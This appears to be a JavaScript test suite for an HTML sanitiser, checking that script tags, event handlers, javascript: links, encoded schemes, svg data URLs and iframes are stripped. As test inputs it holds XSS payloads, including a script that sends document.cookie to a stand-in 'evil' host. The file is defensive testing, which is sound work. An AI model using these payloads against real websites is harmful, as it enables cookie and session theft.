import { sanitize, plainText, toText } from "../server/lib/sanitize.js";
import { results } from "./support.js";

const { check, report } = results();
const out = (h) => sanitize(h);

check(
  "keeps safe structure",
  out("<h2>Title</h2><p>Body</p>") === "<h2>Title</h2><p>Body</p>",
  out("<h2>Title</h2><p>Body</p>")
);
check(
  "drops script element and content",
  !/alert|<script/i.test(out("<p>a</p><script>alert(1)</script><p>b</p>")),
  out("<p>a</p><script>alert(1)</script><p>b</p>")
);
check(
  "drops event handlers",
  !/onerror|onclick/i.test(out('<img src="/x.png" onerror="x"><p onclick="y">t</p>')),
  out('<img src="/x.png" onerror="x"><p onclick="y">t</p>')
);
check(
  "keeps safe img attributes",
  /<img src="\/x.png" alt="d">/.test(out('<img src="/x.png" alt="d" onload="evil">')),
  out('<img src="/x.png" alt="d" onload="evil">')
);
check(
  "allows relative and absolute images",
  /src="\/a.svg"/.test(out('<img src="/a.svg">')),
  out('<img src="/a.svg">')
);
check(
  "rejects svg data URLs",
  !/svg\+xml/.test(out('<img src="data:image/svg+xml;base64,PHN2Zz48Lz4=">')),
  out('<img src="data:image/svg+xml;base64,PHN2Zz48Lz4=">')
);
check(
  "accepts png data URLs",
  /data:image\/png/.test(out('<img src="data:image/png;base64,iVBORw0KGgo=">')),
  out('<img src="data:image/png;base64,iVBORw0KGgo=">')
);
check(
  "blocks javascript: hrefs",
  !/javascript:/i.test(out('<a href="javascript:evil()">x</a>')),
  out('<a href="javascript:evil()">x</a>')
);
check(
  "keeps https and relative links",
  /href="https:\/\/example\.com\/a"/.test(out('<a href="https://example.com/a">x</a>')) &&
    /href="\/services\/"/.test(out('<a href="/services/">x</a>')),
  out('<a href="https://example.com/a">x</a>')
);
check(
  "adds rel=noopener to blank targets",
  /rel="noopener noreferrer"/.test(out('<a href="https://a.example" target="_blank">x</a>')),
  out('<a href="https://a.example" target="_blank">x</a>')
);
check(
  "removes iframe, form, input, style, svg",
  !/<(iframe|form|input|style|svg)/i.test(
    out('<iframe src="//e"></iframe><form><input></form><style>b{}</style><svg onload=x></svg>')
  ),
  out('<iframe src="//e"></iframe><form><input></form><style>b{}</style><svg onload=x></svg>')
);
check(
  "removes unknown tags",
  !/<section|<custom-tag/.test(out("<section>x</section><custom-tag>y</custom-tag>")),
  out("<section>x</section><custom-tag>y</custom-tag>")
);
check(
  "keeps class, drops data-*.onclick",
  /class="card"/.test(out('<div class="card" data-evil="1" onclick="x">t</div>')) &&
    !/data-evil|onclick/.test(out('<div class="card" data-evil="1" onclick="x">t</div>')),
  out('<div class="card" data-evil="1" onclick="x">t</div>')
);
check(
  "neutralises malformed tag",
  !/onerror/i.test(out("< img src=x onerror=alert(1)>")),
  out("< img src=x onerror=alert(1)>")
);
check(
  "double-encoded scheme not revived",
  !/javascript:/i.test(out('<a href="javascript&#58;evil()">x</a>')),
  out('<a href="javascript&#58;evil()">x</a>')
);
check("handles empty input", out("") === "" && out(undefined) === "", JSON.stringify(out(undefined)));
check(
  "preserves tables",
  /<table><thead><tr><th>A<\/th><\/tr><\/thead><tbody><tr><td>1<\/td><\/tr><\/tbody><\/table>/.test(
    out("<table><thead><tr><th>A</th></tr></thead><tbody><tr><td>1</td></tr></tbody></table>")
  ),
  out("<table><thead><tr><th>A</th></tr></thead><tbody><tr><td>1</td></tr></tbody></table>")
);
check(
  "preserves blockquote, lists, code, pre",
  /<blockquote>q<\/blockquote><ul><li>i<\/li><\/ul><pre><code>c<\/code><\/pre>/.test(
    out("<blockquote>q</blockquote><ul><li>i</li></ul><pre><code>c</code></pre>")
  ),
  out("<blockquote>q</blockquote><ul><li>i</li></ul><pre><code>c</code></pre>")
);
check(
  "toText projects searchable text",
  /Hello world/.test(toText("<p>Hello <strong>world</strong></p>")),
  toText("<p>Hello <strong>world</strong></p>")
);
check(
  "plainText kills script content entirely",
  !/evil|fetch/.test(plainText("<script>fetch('//evil/'+document.cookie)</script>Enquiry text.")),
  plainText("<script>fetch('//evil/'+document.cookie)</script>Enquiry text.")
);
check(
  "plainText strips angle brackets",
  !/[<>]/.test(plainText("<img src=x onerror=alert(1)>Title")),
  plainText("<img src=x onerror=alert(1)>Title")
);
check(
  "plainText collapses whitespace",
  plainText("  a\n  b\t c  ") === "a b c",
  JSON.stringify(plainText("  a\n  b\t c  "))
);

process.exit(report("html sanitiser"));
